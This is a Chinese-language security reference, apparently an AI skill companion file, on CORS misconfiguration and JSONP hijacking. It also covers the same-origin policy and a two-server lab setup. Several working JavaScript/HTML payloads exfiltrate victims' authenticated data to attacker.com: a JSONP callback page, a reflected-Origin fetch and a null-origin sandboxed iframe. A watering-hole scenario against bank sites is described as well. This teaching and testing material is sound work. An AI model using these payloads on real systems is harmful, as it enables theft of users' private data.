# CORS 配置错误 — 扩展场景

> 配套 [SKILL.md](./SKILL.md)。包含 JSONP 劫持、同源策略深入解析以及真实世界利用模式。

---

## 1. JSONP 劫持 — 完整攻击场景

### 机制

JSONP（JSON with Padding）将 JSON 数据包裹在函数调用中，从而通过 `<script>` 标签实现跨域数据访问。如果 JSONP 端点返回敏感数据却未校验 Referer/Origin：

```html
<!-- Attacker's page: -->
<script>
function stolen(data) {
    // data contains victim's sensitive information
    fetch('https://attacker.com/collect', {
        method: 'POST',
        body: JSON.stringify(data)
    });
}
</script>
<script src="https://target.com/api/userinfo?callback=stolen"></script>
<!-- Victim's browser sends cookies → authenticated request → JSONP returns stolen({"name":"victim","email":"..."}) -->
```

### 通过 JSONP 的水坑攻击

```text
1. Attacker compromises or creates a popular website (watering hole)
2. Embeds JSONP requests to target sites:
   <script src="https://social-site.com/api/profile?callback=exfil"></script>
   <script src="https://bank-site.com/api/account?callback=exfil"></script>
3. When victim visits the watering hole:
   → Browser sends authenticated requests to social-site and bank-site
   → JSONP responses contain victim's data
   → exfil() function sends data to attacker
```

### 通过 JSONP 的蜜罐去匿名化

安全团队使用 JSONP 来识别匿名访问者：

```html
<!-- Honeypot page includes JSONP from social platforms: -->
<script src="https://weibo.com/api/user?callback=identify"></script>
<script src="https://github.com/api/user?callback=identify"></script>
<!-- If visitor is logged in → JSONP returns their profile → de-anonymized -->
```

---

## 2. 同源策略 — 深入解析

### 定义

当且仅当协议、主机名和端口全部匹配时，两个 URL 才具有同源关系：

| URL A | URL B | 同源？ | 原因 |
|---|---|---|---|
| `http://a.com/p1` | `http://a.com/p2` | 是 | 协议、主机、端口相同 |
| `http://a.com` | `https://a.com` | 否 | 协议不同 |
| `http://a.com` | `http://b.com` | 否 | 主机名不同 |
| `http://a.com` | `http://a.com:8080` | 否 | 端口不同 |
| `http://a.com` | `http://sub.a.com` | 否 | 主机名不同 |

### document.domain 放宽

两个页面都可以设置 `document.domain = "a.com"` 来启用跨子域通信：

```javascript
// On sub1.a.com:
document.domain = "a.com";
// On sub2.a.com:
document.domain = "a.com";
// Now they can access each other's DOM
```

**安全风险**：如果任何一个子域存在 XSS，它就可以设置 `document.domain` 并访问所有做了同样设置的其他子域。

---

## 3. CORS 与 JSONP — 技术对比

| 方面 | JSONP | CORS |
|---|---|---|
| 机制 | `<script>` 标签、回调函数 | `Access-Control-Allow-Origin` 响应头 |
| HTTP 方法 | 仅 GET | 任意方法（非简单请求需预检） |
| 数据格式 | 包裹在函数调用中 | 原生 JSON/XML 等 |
| 错误处理 | 无（脚本要么加载要么失败） | 有（fetch API 可捕获错误） |
| 安全控制 | Referer/回调校验 | Origin 请求头 + 服务端白名单 |
| 浏览器支持 | 全部（传统） | 现代浏览器（IE10+） |
| 凭据处理 | 总是发送 cookie | 仅当 `credentials: include` 且服务端允许时 |

**迁移路径**：将 JSONP 端点替换为正确的 CORS 配置。

---

## 4. CORS 利用 Payload

### 读取已认证数据（反射 Origin）

```javascript
// If server reflects any Origin in Access-Control-Allow-Origin:
fetch('https://target.com/api/sensitive-data', {
    credentials: 'include'  // sends cookies
})
.then(r => r.json())
.then(data => {
    // Exfiltrate:
    fetch('https://attacker.com/collect', {
        method: 'POST',
        body: JSON.stringify(data)
    });
});
```

### Null Origin 利用（沙箱）

```html
<!-- Create null origin via sandboxed iframe: -->
<iframe sandbox="allow-scripts allow-forms" srcdoc="
<script>
fetch('https://target.com/api/data', {credentials:'include'})
.then(r=>r.text())
.then(d=>fetch('https://attacker.com/c?d='+btoa(d)));
</script>
"></iframe>
<!-- Origin header sent as: null -->
<!-- If server allows Access-Control-Allow-Origin: null → exploitable -->
```

---

## 5. 双站点攻击实验模式

使用两个本地服务器测试 JSONP 劫持或 CORS：

```text
Server A (target): localhost:8981 — login page, authenticated API with JSONP
Server B (attacker): localhost:8982 — hosts attack page with JSONP/CORS exploit

Attack flow:
1. Victim logs into Server A (gets session cookie)
2. Victim visits Server B (attacker page)
3. Server B's page includes <script src="http://localhost:8981/api/userinfo?callback=steal">
4. Browser sends Server A's cookies → authenticated JSONP response
5. steal() function on Server B captures the data

Note: for non-localhost testing, change the attack page's target URLs accordingly.
```
